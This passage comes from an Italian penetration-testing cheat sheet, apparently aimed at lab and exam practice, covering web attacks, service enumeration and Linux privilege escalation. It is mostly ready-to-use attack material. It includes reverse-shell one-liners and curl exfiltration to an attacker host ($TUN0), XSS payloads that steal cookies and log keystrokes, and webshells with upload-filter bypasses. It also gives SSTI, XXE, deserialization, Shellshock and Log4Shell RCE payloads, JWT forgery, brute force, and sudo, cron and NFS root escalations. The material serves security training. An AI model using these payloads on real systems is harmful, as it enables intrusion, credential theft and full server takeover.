#- -C username,password --dump : estrae (dump) le colonne scelte
sqlmap -r req.txt --batch -D <DB> --tables
sqlmap -r req.txt --batch -D <DB> -T users --columns
sqlmap -r req.txt --batch -D <DB> -T users -C username,password --dump

# 4. Dump mirato / tutto il DB
#> Svuota l'intero database in un colpo: comodo ma lento e rumoroso su DB grandi
#- --dump-all : estrae tutte le tabelle di tutti i database
sqlmap -r req.txt --batch -D <DB> --dump-all

# 5. Forza livello/rischio e specifica il parametro + DBMS
#> Se non trova nulla, alza level/risk e indica parametro e DBMS per testare payload più aggressivi
#- -p id : testa solo il parametro indicato
#- --dbms=mysql : assume questo DBMS (salta il fingerprinting)
#- --level=5 --risk=3 : massima profondità dei test e payload più rischiosi
sqlmap -r req.txt --batch -p id --dbms=mysql --level=5 --risk=3

# 6. Shell SQL interattiva e shell sul sistema operativo
#> `--os-shell` carica una webshell e dà RCE sul server: il salto da SQLi a shell di sistema
#- --sql-shell : apre un prompt SQL interattivo sul DB
#- --os-shell : tenta di ottenere una shell OS sul server (via webshell o UDF)
sqlmap -r req.txt --batch --sql-shell
sqlmap -r req.txt --batch --os-shell

# 7. Lettura/scrittura file sul server
#> Con privilegio FILE: leggi file sensibili o scrivi una webshell nella webroot per ottenere RCE
#- --file-read=<path> : legge un file dal server
#- --file-write=<locale> --file-dest=<remoto> : carica un file locale nel percorso remoto indicato
sqlmap -r req.txt --batch --file-read=/etc/passwd
sqlmap -r req.txt --batch --file-write=shell.php --file-dest=/var/www/html/shell.php

# 8. Bypass WAF con tamper e cookie di sessione
#> I tamper offuscano i payload per eludere il WAF; `--random-agent` varia lo User-Agent a ogni richiesta
#- --tamper=<script,...> : applica script di offuscamento ai payload per eludere il WAF
#- --random-agent : usa uno User-Agent casuale a ogni richiesta
sqlmap -r req.txt --batch --tamper=space2comment,between --random-agent
```

### 11.4 Command Injection (OS Command)
Esecuzione di comandi OS tramite parametri non sanificati:
```bash
# 1. Separatori di comando da provare nel parametro
#> Chiudono il comando atteso e ne accodano uno tuo: prova ogni separatore finché `id` risponde
; id      | id      || id      & id      && id      `id`      $(id)

# 2. Payload URL-encoded (newline, pipe, semicolon)
#> Se i caratteri speciali vengono filtrati nella URL, inviali codificati (%0a = newline, ecc.)
%0a id      %3b id      %7c id

# 3. Blind — conferma via time delay o DNS/HTTP out-of-band
#> Se non vedi l'output, prova che esegui: un ritardo di SLEEP o una callback DNS/HTTP verso di te
; sleep 5      | ping -c 3 $TUN0      ; curl http://$TUN0/$(whoami)

# 4. Blind — exfiltration output verso il tuo listener
#> Spedisci l'output del comando (in base64) al tuo server HTTP e leggilo nei log di accesso
; curl http://$TUN0:8000/$(id | base64)

# 5. Reverse shell bash (avvia prima nc -lvnp $LPORT)
#> Il salto da command injection a shell interattiva: metti in ascolto nc e lancia questo payload
; bash -c 'bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1'

# 6. Bypass filtri su spazi e parole chiave
#> Aggira blacklist e blocco degli spazi: concatenazione, wildcard e `<` al posto dello spazio
cat</etc/passwd      c''at /etc/passwd      /???/??t /etc/passwd      {cat,/etc/passwd}
```

### 11.5 SSRF (Server-Side Request Forgery)
Forzare il server a fare richieste verso target interni:
```bash
# 1. Accesso a servizi interni / localhost
#> Il server fa la richiesta al posto tuo: raggiungi pannelli e servizi legati solo a localhost
http://127.0.0.1/admin      http://localhost:8080      http://127.0.0.1:3306

# 2. Bypass filtri su 127.0.0.1 (rappresentazioni alternative)
#> Se la blacklist blocca "127.0.0.1"/"localhost", usa forme equivalenti che puntano comunque a localhost
http://127.1      http://0.0.0.0      http://[::1]      http://2130706433      http://0x7f000001

# 3. Cloud metadata (AWS/GCP) — furto credenziali IAM
#> Su cloud l'endpoint 169.254.169.254 espone le credenziali IAM temporanee della macchina: loot immediato
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/

# 4. Wrapper di schema per leggere file o colpire altri protocolli
#> Cambiando schema leggi file (file://) o parli con servizi interni; gopher:// forgia pacchetti arbitrari (es. Redis)
file:///etc/passwd      dict://127.0.0.1:6379/info      gopher://127.0.0.1:6379/_

# 5. Port scanning interno (fuzz della porta, osserva risposte/tempi)
#> Variando la porta e guardando errore/tempo di risposta, mappi i servizi interni non esposti
http://127.0.0.1:FUZZ
```

### 11.6 Cross-Site Scripting (XSS)
Payload per reflected/stored/DOM XSS e furto sessione:
```bash
# 1. Proof of concept
#> Conferma l'esecuzione di JS nel browser della vittima: `document.domain` prova il contesto colpito
<script>alert(document.domain)</script>

# 2. Bypass filtri comuni (event handler, tag alternativi)
#> Se `<script>` è bloccato, esegui JS tramite event handler (onerror/onload) di tag leciti
<img src=x onerror=alert(1)>      <svg onload=alert(1)>      <body onload=alert(1)>

# 3. Furto cookie verso il tuo listener (avvia: python3 -m http.server 8000)
#> Stored XSS su area admin: ruba il cookie di sessione e dirottalo per impersonare l'amministratore
<script>new Image().src='http://$TUN0:8000/c='+document.cookie</script>
<script>fetch('http://$TUN0:8000/?c='+btoa(document.cookie))</script>

# 4. Keylogger / furto credenziali da form
#> Se il cookie è HttpOnly, cattura i tasti premuti nei form di login per rubare le credenziali digitate
<script>document.onkeypress=function(e){fetch('http://$TUN0:8000/k='+e.key)}</script>

# 5. Bypass con encoding (quando < > sono filtrati)
#> Esci dall'attributo con `">`, usa lo schema javascript: o entità HTML per aggirare la sanitizzazione
"><script>alert(1)</script>      javascript:alert(1)      &lt;script&gt;
```

### 11.7 LFI / RFI (Local/Remote File Inclusion) & LFI2RCE
Inclusione di file locali/remoti ed escalation a RCE:
```bash
# 1. Lettura file sensibili (path traversal)
#> Risali le cartelle per leggere file fuori dalla webroot; `....//` e `%00` aggirano filtri e troncano l'estensione
../../../../etc/passwd      ....//....//etc/passwd      /etc/passwd%00

# 2. PHP filter — leggere il sorgente PHP in base64
#> Un normale include eseguirebbe il PHP: il filtro base64 te lo restituisce come testo da decodificare e leggere
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config

# 3. data:// wrapper — esecuzione codice PHP inline (richiede allow_url_include)
#> Passi direttamente codice PHP (qui in base64) da far eseguire: LFI che diventa RCE senza file sul disco
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+

# 4. LFI2RCE — PHP filter chain (genera la catena con php_filter_chain_generator)
#> Trucco moderno: concatena filtri php:// per materializzare il tuo payload PHP ed eseguirlo, anche senza upload
#- --chain '<payload>' : codice PHP che lo script trasforma in una catena di filtri php:// da dare in pasto all'LFI
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'

# 5. Log poisoning — inietta PHP nello User-Agent, poi includi il log
#> Scrivi PHP in un campo che finisce nei log (User-Agent); includendo poi il file di log, il PHP viene eseguito
#- curl -A "<payload>" : imposta lo User-Agent con codice PHP (finirà nel file di log del server)
curl -A "<?php system(\$_GET['c']); ?>" http://$DOMAIN/
# includi poi: /var/log/apache2/access.log  oppure /var/log/nginx/access.log  (&c=id)

# 6. Wrapper /proc/self/environ e expect
#> /proc/self/environ riflette lo User-Agent (poisonabile come i log); expect:// esegue comandi se l'estensione è attiva
/proc/self/environ      expect://id

# 7. RFI — includi shell remota (richiede allow_url_include=On)
#> Se è permesso includere URL remoti, fai caricare la tua webshell dal tuo server HTTP: RCE diretta
http://$DOMAIN/?page=http://$TUN0:8000/shell.txt
```

### 11.8 SSTI (Server-Side Template Injection)
Iniezione nei template engine → spesso RCE diretta:
```bash
# 1. Detection — polyglot che rompe più engine
#> Se un input finisce in un template, questo polyglot genera errori rivelatori: segnale di SSTI
${{<%[%'"}}%\      {{7*7}}      ${7*7}      <%= 7*7 %>      #{7*7}

# 2. Conferma engine (Jinja2/Twig restituiscono 49, altrimenti testa gli altri)
#> Se `{{7*7}}` diventa 49 è SSTI; `{{7*'7'}}` distingue l'engine (7777777 = Jinja2, 49 = Twig)
{{7*'7'}}      ${{7*7}}      {{7*7}}

# 3. Jinja2 (Python/Flask) — RCE
#> Dagli oggetti del template risali ai globals Python e a `os` per eseguire comandi: SSTI → RCE
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# 4. Jinja2 — reverse shell
#> Stessa catena ma lancia una reverse shell: metti in ascolto nc e ottieni una shell interattiva
{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1"').read() }}

# 5. Twig (PHP) — RCE
#> Su Twig i filtri `filter`/`map` applicano `system()` al tuo comando: esecuzione su template PHP
{{['id']|filter('system')}}      {{['id']|map('system')|join}}

# 6. Freemarker (Java) — RCE
#> Su app Java/Freemarker la utility Execute lancia comandi di sistema dal template
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

### 11.9 XXE (XML External Entity)
Lettura file e SSRF tramite parsing XML non sicuro:
```bash
# 1. Lettura file locale (inietta nel body XML)
#> Definisci un'entità esterna che punta a un file: il parser lo legge e lo riflette nella risposta
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>

# 2. PHP filter per leggere sorgenti (evita errori di parsing)
#> I sorgenti PHP contengono caratteri che rompono l'XML: il filtro base64 li rende leggibili senza errori
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>

# 3. SSRF tramite XXE
#> L'entità esterna può puntare a un URL interno: usi il parser come proxy per colpire la rete interna/metadata
<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]>

# 4. OOB / Blind XXE — DTD esterno (hostalo con python3 -m http.server)
#> Quando l'output non torna in risposta: esfiltra i dati verso un DTD sul tuo server (canale out-of-band)
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://$TUN0:8000/evil.dtd"> %p;]>
```

### 11.10 File Upload Bypass → Webshell
Bypass dei controlli di upload per caricare una webshell:
```bash
# 1. Webshell PHP minimale (salva come shell.php)
#> Il payload da caricare: una volta sul server, esegue qualsiasi comando passato nel parametro cmd
<?php system($_GET['cmd']); ?>

# 2. Estensioni alternative se .php è bloccato
#> Se ".php" è in blacklist, queste estensioni vengono comunque eseguite come PHP da molti server
shell.phtml   shell.php3   shell.php5   shell.phar   shell.pHp

# 3. Doppia estensione / null byte / content-type spoof
#> Inganna il controllo sull'estensione o sul MIME type facendo sembrare il file un'innocua immagine
shell.php.jpg      shell.php%00.jpg      (Content-Type: image/jpeg)

# 4. Magic bytes GIF per superare il controllo di tipo immagine
#> Se il server verifica i primi byte: `GIF89a` lo convince che sia una GIF, ma il PHP in coda viene eseguito
GIF89a;<?php system($_GET['cmd']); ?>

# 5. .htaccess per far eseguire estensioni arbitrarie come PHP
#> Carichi un .htaccess che dice ad Apache di eseguire i .jpg come PHP: aggira ogni filtro sull'estensione
echo "AddType application/x-httpd-php .jpg" > .htaccess

# 6. Trigger della webshell caricata
#> Trovata la URL del file caricato, richiamala con ?cmd= per eseguire comandi e ottenere RCE
#- ?cmd=id : parametro letto dalla webshell (system($_GET['cmd'])) che esegue il comando indicato
curl "http://$DOMAIN/uploads/shell.php?cmd=id"
```

### 11.11 Autenticazione & JWT
Attacchi a sessioni, token e meccanismi di autenticazione:
```bash
# 1. Decodifica e ispezione di un JWT
#> Il payload del JWT è solo base64: decodificalo per leggere ruolo/utente e capire cosa manipolare
#- cut -d. -f2 : prende la seconda parte del token (il payload, separato da punti)
#- base64 -d : decodifica il payload base64url in JSON leggibile
echo '<JWT>' | cut -d. -f2 | base64 -d 2>/dev/null; echo

# 2. jwt_tool — analisi e test automatici di vulnerabilità
#> Passa in rassegna le debolezze note del token (alg:none, firma debole, kid injection) in automatico
#- -M at : esegue tutti i test (All Tests) sul token
jwt_tool <JWT> -M at

# 3. Attacco "alg:none" (firma rimossa)
#> Se il server accetta alg "none", togli la firma e modifichi liberamente il payload (es. diventi admin)
#- -X a : applica l'exploit "alg:none" (rimuove la firma)
jwt_tool <JWT> -X a

# 4. Crack della chiave di firma HS256 con wordlist
#> La firma HS256 usa un segreto: se è debole lo craccchi offline e poi forgi token validi a piacere
#- -C : modalità crack della firma; -d <wordlist> dizionario da provare
#- hashcat -m 16500 : modalità hash JWT (HS256) per craccare il segreto con la GPU
jwt_tool <JWT> -C -d /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# 5. Forgia un nuovo token con la chiave trovata
#> Con il segreto in mano, firma un token con i claim che vuoi (ruolo admin, altro utente): accesso completo
#- -S hs256 : algoritmo di firma; -p '<secret>' il segreto craccato; -T modifica interattiva dei claim
jwt_tool <JWT> -S hs256 -p '<secret>' -T
```

### 11.12 Deserializzazione Insicura
Sfruttamento di deserializzazione non sicura (PHP / Python / Node):
```bash
# 1. PHP — oggetto serializzato malevolo (POP chain / phpggc)
#> Se l'app fa unserialize() di input controllato, phpggc crea una gadget chain che esegue comandi
#- phpggc Monolog/RCE1 system id : genera una gadget chain (Monolog) che chiama system("id")
#- -o payload.txt : salva l'oggetto serializzato su file
phpggc Monolog/RCE1 system id -o payload.txt

# 2. Python pickle — RCE in fase di deserializzazione (genera il payload)
#> pickle.loads() su dati non fidati = RCE: `__reduce__` fa eseguire os.system al momento del deserialize
python3 -c 'import pickle,os,base64;print(base64.b64encode(pickle.dumps(type("x",(object,),{"__reduce__":lambda s:(os.system,("id",))})())).decode())'

# 3. Node.js — node-serialize IIFE payload
#> node-serialize esegue le funzioni marcate `_$$ND_FUNC$$_`: una IIFE lancia comandi al deserialize
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}

# 4. Java — ysoserial per gadget chain comuni
#> Su app Java che deserializzano oggetti, ysoserial genera la gadget chain (es. CommonsCollections) per RCE
#- java -jar ysoserial.jar CommonsCollections5 'id' : genera l'oggetto Java serializzato che esegue "id"
#- base64 -w0 : codifica l'oggetto in base64 su una sola riga (pronto da inviare)
java -jar ysoserial.jar CommonsCollections5 'id' | base64 -w0
```

### 11.13 Exploit Web/Service Noti (Shellshock, Log4Shell)
Vulnerabilità ad alto impatto frequenti su macchine easy/medium:
```bash
# 1. Shellshock (CVE-2014-6271) — CGI bash injection via header User-Agent
#> Vecchi script CGI passano gli header a bash: la stringa `() { :; };` inietta ed esegue il comando in coda
#- curl -H 'User-Agent: ...' : invia l'header malevolo (lo script CGI lo passa a bash ed esegue il comando)
curl -H 'User-Agent: () { :; }; echo; /bin/bash -c "id"' http://$DOMAIN/cgi-bin/<script>.sh

# 2. Shellshock — reverse shell
#> Stesso bug ma lancia una reverse shell: metti nc in ascolto e ottieni accesso al server
#- -H 'User-Agent: ...bash -i >& /dev/tcp/...' : stesso vettore ma il comando apre una reverse shell verso di te
curl -H 'User-Agent: () { :; }; /bin/bash -c "bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1"' http://$DOMAIN/cgi-bin/status

# 3. Log4Shell (CVE-2021-44228) — JNDI injection nei campi input/header
#> App Java con Log4j: se un input loggato contiene `${jndi:...}`, il server scarica ed esegue la tua classe
${jndi:ldap://$TUN0:1389/a}
# avvia il server di exploit: java -jar JNDIExploit.jar -i $TUN0 -p 8888

# 4. Log4Shell — payload comune in User-Agent / X-Forwarded-For
#> Infila il payload JNDI negli header che l'app registra; la callback LDAP porta all'esecuzione del comando
#- -H 'X-Api-Version: ${jndi:ldap://...}' : infila il payload JNDI in un header che l'app logga con Log4j
curl http://$DOMAIN/ -H 'X-Api-Version: ${jndi:ldap://'$TUN0':1389/Basic/Command/Base64/<b64cmd>}'

# 5. Ricerca exploit pubblici per il servizio/versione individuato
#> Sempre: identificata la versione esatta di un servizio, cerca un PoC pronto prima di procedere a mano
#- searchsploit <servizio> <versione> : cerca nel database Exploit-DB locale exploit per quel servizio/versione
searchsploit <servizio> <versione>
```

---

## 12. Enumerazione Servizi Estesa & Brute Force

Enumerazione approfondita dei servizi di rete classici (SMB, RPC, LDAP, SNMP, NFS) e attacchi a password, indispensabili sia su HTB sia all'esame (fase SMB null-session).

### 12.1 SMB — Enumerazione Approfondita
Looting completo di share, utenti e policy via SMB/RPC:
```bash
# 1. netexec — null session, guest e check firma/signing
#> Primo colpo senza credenziali: elenca share e, con rid-brute, ricava gli utenti del dominio
#- -u '' -p '' : credenziali vuote (null session); 'guest' prova l'account ospite
#- --shares : elenca le share e i permessi di accesso
#- --users --rid-brute : ricava gli utenti ciclando i RID (anche senza elenco diretto)
netexec smb $IP -u '' -p '' --shares
netexec smb $IP -u 'guest' -p '' --shares
netexec smb $IP -u '' -p '' --users --rid-brute

# 2. smbmap — permessi di lettura/scrittura sulle share
#> Mostra a colpo d'occhio dove hai READ/WRITE: una share scrivibile è spesso la via d'ingresso
#- -H $IP : host bersaglio; -u/-p utente e password (null = sessione anonima)
#- -R : elenca ricorsivamente il contenuto delle share
#- --depth 5 : profondità massima della ricorsione
smbmap -H $IP -u null -p ''
smbmap -H $IP -u '$USER' -p '$PASS' -R --depth 5

# 3. smbclient — accesso anonimo, lista ed estrazione ricorsiva
#> Scarica in blocco tutto il contenuto delle share leggibili: cerca config, backup e credenziali nei file
#- -L //$IP : elenca (list) le share disponibili
#- -N : nessuna password (accesso anonimo)
#- -c 'recurse ON; prompt OFF; mget *' : comandi batch — ricorsivo, senza conferme, scarica tutto
smbclient -L //$IP -N
smbclient //$IP/Shares -N -c 'recurse ON; prompt OFF; mget *'

# 4. enum4linux-ng — enumerazione all-in-one (utenti, gruppi, policy, share)
#> Un solo comando che raccoglie utenti, gruppi, password policy e share: panoramica SMB completa
#- -A : esegue tutti i controlli (utenti, gruppi, share, policy)
enum4linux-ng -A $IP

# 5. rpcclient — enumerazione tramite null session
#> Via MS-RPC (anche anonima) estrai elenco utenti e gruppi del dominio da usare per spraying/roasting
#- -U '' -N : utente vuoto e nessuna password (null session)
#- -c '<comando>' : esegue un comando rpcclient (enumdomusers/querydispinfo/enumdomgroups) ed esce
rpcclient -U '' -N $IP -c 'enumdomusers'
rpcclient -U '' -N $IP -c 'querydispinfo'
rpcclient -U '' -N $IP -c 'enumdomgroups'
```

### 12.2 LDAP / Active Directory da Linux
Enumerazione del dominio da macchina attaccante Linux:
```bash
# 1. Naming context e bind anonimo
#> Ricava il base DN del dominio (es. DC=eh,DC=local) necessario per tutte le query LDAP successive
#- -x : autenticazione semplice (qui anonima)
#- -H ldap://$IP : URI del server LDAP
#- -s base namingcontexts : legge solo l'entry radice per ottenere i naming context
ldapsearch -x -H ldap://$IP -s base namingcontexts

# 2. Dump completo dell'albero (anonimo o con credenziali)
#> Scarica tutto l'albero AD: utenti, gruppi e spesso password nei campi description/info
#- -b "DC=...": base DN da cui partire per la ricerca
#- -D '<user>' -w '<pass>' : bind autenticato con utente e password
ldapsearch -x -H ldap://$IP -b "DC=domain,DC=local"
ldapsearch -x -H ldap://$IP -D '$USER@$DOMAIN' -w '$PASS' -b "DC=domain,DC=local"

# 3. netexec LDAP — utenti, descrizioni e password nei campi descrizione
#> Elenca gli utenti e, con get-desc-users, legge le descrizioni: capita di trovarci password in chiaro
#- --users : elenca gli utenti del dominio
#- -M get-desc-users : modulo che legge il campo description di ogni utente
netexec ldap $IP -u '$USER' -p '$PASS' --users
netexec ldap $IP -u '$USER' -p '$PASS' -M get-desc-users

# 4. Enumerazione utenti Kerberos senza credenziali (kerbrute)
#> Senza alcuna credenziale, verifica quali username esistono nel dominio interrogando Kerberos (silenzioso)
#- userenum : modalità enumerazione utenti; -d dominio; --dc IP del Domain Controller
#- <wordlist> : lista di username da provare contro Kerberos
kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# 5. BloodHound ingestion da Linux (rusthound-ce / bloodhound-python)
#> Raccoglie il grafo del dominio da caricare in BloodHound: così trovi il percorso più breve a Domain Admin
#- rusthound-ce -i $IP -d $DOMAIN -z : collector in Rust; -z comprime l'output in uno zip
#- bloodhound-python -ns $IP -c all --zip : -ns il DNS/DC, -c all raccoglie tutti i dati, --zip comprime
rusthound-ce -i $IP -u '$USER' -p '$PASS' -d $DOMAIN -z
bloodhound-python -u '$USER' -p '$PASS' -d $DOMAIN -ns $IP -c all --zip
```

### 12.3 SNMP
Estrazione informazioni di sistema via SNMP (UDP 161):
```bash
# 1. Brute force della community string
#> La community è come una password SNMP: indovinala (spesso 'public') per sbloccare tutte le query
#- onesixtyone -c <file> : prova le community string del file contro l'host
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP

# 2. Walk completo dell'albero MIB (community 'public')
#> Dump di tutto ciò che SNMP espone: processi con argomenti (a volte password), utenti, software, rete
#- -v2c : versione 2c del protocollo SNMP
#- -c public : community string da usare per autenticarsi
snmpwalk -v2c -c public $IP

# 3. Estrazione mirata: processi, utenti, software, porte, comandi
#> Interroga solo i rami utili: gli argomenti dei processi in esecuzione nascondono spesso credenziali
#- <OID> : ramo MIB specifico da interrogare (utenti, processi in esecuzione, ecc.)
#- snmpbulkwalk : come snmpwalk ma usa richieste bulk (più veloce su alberi grandi)
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25   # utenti
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.2  # processi in esecuzione
snmpbulkwalk -v2c -c public $IP
```

### 12.4 NFS
Montaggio ed escalation tramite share NFS esportate:
```bash
# 1. Lista degli export disponibili
#> Mostra quali cartelle il server NFS condivide e con quali restrizioni: il punto di partenza
#- showmount -e $IP : mostra la lista degli export (-e) del server NFS
showmount -e $IP

# 2. Montaggio dello share (senza lock)
#> Monta la share in locale e sfogliala come una cartella: cerca chiavi SSH, backup e file sensibili
#- mount -t nfs : monta un filesystem di tipo NFS
#- -o nolock : disabilita il file locking (evita problemi se il servizio lockd non risponde)
sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock $IP:/share /mnt/nfs

# 3. Verifica di no_root_squash (vedi sezione 13.4 per l'escalation)
#> Se l'export ha no_root_squash, il tuo root locale è root anche sulla share: apre la privesc (vedi 13.4)
#- cat /etc/exports : mostra le opzioni degli export (cerca no_root_squash); ls -la i permessi sulla share
cat /etc/exports 2>/dev/null; ls -la /mnt/nfs
```

### 12.5 Brute Force Credenziali
Attacchi a password su servizi di rete e form web:
```bash
# 1. SSH
#> Forza la password di un utente noto su SSH: usalo solo quando hai già un username valido
#- -l $USER : singolo username (-L <file> per una lista)
#- -P <wordlist> : lista di password da provare
#- ssh://$IP : servizio e bersaglio
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP

# 2. FTP
#> Prova lista utenti × password su FTP: utile se l'anonimo è chiuso ma il servizio è esposto
#- -L users.txt : lista di username da provare
#- ftp://$IP : servizio FTP bersaglio
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://$IP

# 3. HTTP POST form (adatta parametri e stringa di fallimento)
#> Brute force di un form di login: la stringa finale ("Invalid") dice a hydra come riconoscere il fallimento
#- http-post-form "<path>:<body>:<fail>" : percorso, corpo della POST (^USER^/^PASS^) e stringa di fallimento
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# 4. HTTP Basic Auth
#> Attacca il popup di autenticazione Basic del browser; `-f` ferma al primo successo
#- -f : ferma al primo login valido trovato
#- http-get / : attacca l'autenticazione Basic sul percorso indicato
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt -f $IP http-get /

# 5. Password spraying SMB/WinRM (una password su molti utenti)
#> Una sola password comune su tutti gli utenti: evita i lockout a cui porterebbe il brute force classico
#- -u users.txt -p 'Winter2024!' : prova l'unica password su ogni utente del file
#- --continue-on-success : non si ferma al primo successo (trova tutti gli utenti con quella password)
netexec smb $IP -u users.txt -p 'Winter2024!' --continue-on-success
```

---

## 13. Privilege Escalation — Arsenale Esteso

Vettori di privilege escalation Linux oltre i Quick Wins della sezione 7: tecniche concrete e CVE noti sfruttabili su macchine easy/medium.

### 13.1 Sudo & GTFOBins (pattern comuni)
Abuso di binari eseguibili via sudo (consulta sempre GTFOBins per il binario specifico):
```bash
# 1. Mappa cosa puoi eseguire come root
#> SEMPRE il primo comando di privesc: elenca i binari lanciabili via sudo, spesso la via più rapida a root
#- sudo -l : elenca le regole sudo del tuo utente (cosa puoi eseguire e se serve password)
sudo -l

# 2. Shell dirette da binari comuni
#> Se puoi eseguirne uno come root, questi binari aprono una shell root: cerca il tuo su GTFOBins
#- vim -c ':!/bin/sh' : esegue un comando shell da dentro vim; less/find/awk/env/python3 fanno lo stesso
#- find . -exec /bin/sh \; -quit : usa l'azione -exec per lanciare una shell e poi si ferma (-quit)
#- awk 'BEGIN{system(...)}' : esegue un comando di sistema all'avvio dello script awk
sudo vim -c ':!/bin/sh'
sudo less /etc/profile   # poi: !/bin/sh
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo env /bin/sh
sudo python3 -c 'import os;os.system("/bin/sh")'

# 3. LD_PRELOAD / LD_LIBRARY_PATH se presenti in env_keep
#> Se sudo preserva LD_PRELOAD, carichi una libreria tua che gira come root all'avvio del binario
#- LD_PRELOAD=/tmp/shell.so : forza il caricamento della tua libreria prima del binario eseguito via sudo
sudo LD_PRELOAD=/tmp/shell.so <binario>

# 4. Sudo < 1.9.5p2 — Baron Samedit (CVE-2021-3156) heap overflow
#> Bug in sudo stesso: su versioni vulnerabili dà root a chiunque, senza bisogno di regole sudo particolari
#- sudoedit -s '\' <arg lungo> : -s abilita la shell mode; l'argomento malformato innesca l'overflow dell'heap
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # vulnerabile se crash/segfault
```

### 13.2 SUID/SGID & Capabilities Avanzate
Ricerca ed exploit di binari SUID e capabilities pericolose:
```bash
# 1. Trova tutti i binari SUID/SGID
#> I binari SUID girano come il proprietario (spesso root): cerca quelli non standard e verificali su GTFOBins
#- -perm -4000 : trova i file con bit SUID (4000 in ottale)
#- -perm -2000 : trova i file con bit SGID (2000 in ottale)
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null

# 2. Capabilities pericolose (cap_setuid, cap_dac_read_search)
#> Alternativa moderna al SUID: una capability come cap_setuid su python/perl basta per diventare root
#- getcap -r / : cerca ricorsivamente da / i binari con capabilities impostate
getcap -r / 2>/dev/null

# 3. Exploit cap_setuid su python/perl
#> Se il binario ha cap_setuid, imposti UID 0 e apri una shell root direttamente
#- os.setuid(0) : imposta l'UID a 0 (root) sfruttando la capability cap_setuid del binario
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'

# 4. cap_dac_read_search — leggi qualsiasi file (es. /etc/shadow)
# usa il binario dotato della cap per esfiltrare file protetti
```

### 13.3 Cron, PATH Hijacking & Wildcard Injection
Abuso di job schedulati e wildcard non quotate:
```bash
# 1. Enumerazione cron di sistema e utente
#> Cerca job schedulati che girano come root: uno script scrivibile o un path debole è privesc sicura
#- cat /etc/crontab : mostra i job di sistema; ls -la /etc/cron.* le cartelle cron; crontab -l il crontab dell'utente
cat /etc/crontab; ls -la /etc/cron.*; crontab -l

# 2. Monitoraggio processi in tempo reale (cattura cron nascosti) con pspy
#> Senza essere root, vedi i processi/cron che partono: scopre job pianificati non elencati in crontab
#- ./pspy64 : monitora in tempo reale processi e cron senza bisogno di privilegi
./pspy64

# 3. PATH hijacking — se lo script root chiama un binario senza path assoluto
#> Se un job root chiama un comando senza percorso assoluto, metti un tuo binario prima nel PATH ed eseguilo come root
#- echo ... > /tmp/<binario>; chmod +x : crea un binario fasullo col nome atteso dal job root
#- export PATH=/tmp:$PATH : mette /tmp davanti al PATH, così viene trovato il tuo binario invece di quello reale
echo -e '#!/bin/bash\nchmod +s /bin/bash' > /tmp/<binario>; chmod +x /tmp/<binario>; export PATH=/tmp:$PATH

# 4. Wildcard injection con tar (script root fa 'tar * ' in dir scrivibile)
#> Se un job root fa `tar *` in una cartella scrivibile, crei file-opzione che tar interpreta come flag ed esegui comandi
#- file di nome '--checkpoint=1' e '--checkpoint-action=exec=...' : la wildcard * li passa a tar come opzioni
#- checkpoint-action=exec=sh shell.sh : fa eseguire a tar il tuo script a un checkpoint
echo 'chmod +s /bin/bash' > shell.sh
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'

# 5. Script scrivibile eseguito da root — inietta reverse shell
#> Se puoi scrivere su uno script lanciato da root, aggiungi una reverse shell e aspetta l'esecuzione
#- echo '...' >> <script> : accoda (>>) una riga di reverse shell allo script eseguito da root
echo 'bash -c "bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1"' >> /path/writable_script.sh
```

### 13.4 NFS no_root_squash
Escalation tramite export NFS con no_root_squash (SUID binary da root):
```bash
# 1. Conferma no_root_squash negli export remoti
#> Con no_root_squash il root sul tuo PC resta root dentro la share: condizione necessaria per questo attacco
#- showmount -e $IP : elenca gli export; cat /etc/exports mostra le opzioni (cerca no_root_squash)
showmount -e $IP; cat /etc/exports

# 2. Monta lo share da attaccante e crea un binario SUID root
#> Da root locale crei nella share una bash SUID di proprietà di root: la vittima la vedrà come SUID root
#- mount -t nfs -o nolock : monta la share NFS senza file locking
#- chown root:root + chmod +s : rende la bash di proprietà di root e le imposta il bit SUID
sudo mount -t nfs -o nolock $IP:/share /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash && sudo chown root:root /mnt/nfs/rootbash && sudo chmod +s /mnt/nfs/rootbash

# 3. Sulla vittima: esegui il binario SUID per ottenere root
#> Lanci la bash SUID appena creata con `-p` (mantiene i privilegi) e ottieni una shell root sul target
#- bash -p : mantiene i privilegi effettivi (non li abbandona), dando una shell root grazie al bit SUID
/share/rootbash -p
```

